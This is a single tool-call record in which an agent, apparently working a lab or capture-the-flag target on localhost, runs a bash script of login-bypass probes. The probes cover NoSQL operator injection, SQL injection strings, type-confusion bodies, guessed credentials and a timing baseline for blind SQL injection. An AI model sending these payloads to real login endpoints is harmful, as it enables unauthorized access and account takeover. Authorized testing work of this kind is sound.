# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 命中token即登录成功转profile探测；全部失败则尝试浏览器登录与SQLi时间盲注","directly_call_identifier":"auth_injection_probe","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"B=http://127.0.0.1:32876\n# NoSQL/JSON注入与变体探测, 基线: 401 {\"message\":\"Wrong credentials.\",\"error\":true} 45字节\nprobe(){\n  local desc=\"$1\" body=\"$2\"\n  local r\n  r=$(curl -s -w '|%{http_code}|%{size_download}' -X POST \"$B/api/auth\" -H 'Content-Type: application/json' -d \"$body\" --max-time 8)\n  echo \"[$desc] $r\"\n}\nprobe 'nosql-ne-password' '{\"email\":\"admin@manapool.com\",\"password\":{\"$ne\":\"\"}}'\nprobe 'nosql-ne-password-2' '{\"email\":\"admin@manapool.com\",\"password\":{\"$ne\":null}}'\nprobe 'nosql-regex' '{\"email\":{\"$regex\":\"admin.*\"},\"password\":{\"$ne\":\"\"}}'\nprobe 'nosql-email-ne' '{\"email\":{\"$ne\":\"x\"},\"password\":{\"$ne\":\"\"}}'\nprobe 'nosql-gt' '{\"email\":{\"$gt\":\"\"},\"password\":{\"$gt\":\"\"}}'\nprobe 'empty-email' '{\"email\":\"\",\"password\":\"\"}'\nprobe 'nojson-email' '{\"email\":[\"admin@manapool.com\"],\"password\":\"password\"}'\nprobe 'true-both' '{\"email\":true,\"password\":true}'\nprobe 'string-concat' '{\"email\":\"admin@manapool.com'--\",\"password\":\"x\"}'\nprobe 'or' '{\"email\":\"admin@manapool.com\",\"password\":\"'||'\"}'\nprobe 'admin-no-tld' '{\"email\":\"admin\",\"password\":\"admin\"}'\nprobe 'user-will' '{\"email\":\"will@manapool.com\",\"password\":\"willrogers\"}'\necho '--- timing baseline for blind sqli ---'\ntime curl -s -o /dev/null -X POST \"$B/api/auth\" -H 'Content-Type: application/json' -d '{\"email\":\"admin@manapool.com\",\"password\":\"x\"}' --max-time 10\necho done","timeout":90}}
```

